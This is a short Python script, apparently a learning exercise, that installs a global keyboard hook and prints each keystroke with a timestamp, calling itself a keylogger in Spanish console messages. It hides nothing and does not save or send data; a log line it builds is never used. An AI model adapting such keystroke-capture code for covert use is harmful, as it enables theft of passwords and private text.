import keyboard
from datetime import datetime

def teclas(event):
    hora = datetime.now().strftime("%H:%M:%S")
    tecla = event.name
    
    if len(tecla) > 1:
        tecla = f"[{tecla.upper()}]"
    
    linea = f"{hora} - {tecla}\n"
    
    print(f"Grabado: {tecla} a las {hora}")

print("Keylogger activo - grabando TODAS las teclas")
print("Para salir: CTRL + C")

print(f"\n--- Empezó: {datetime.now()} ---\n")

keyboard.on_press(teclas)

try:
    keyboard.wait()
except KeyboardInterrupt:
    print("\nParando...")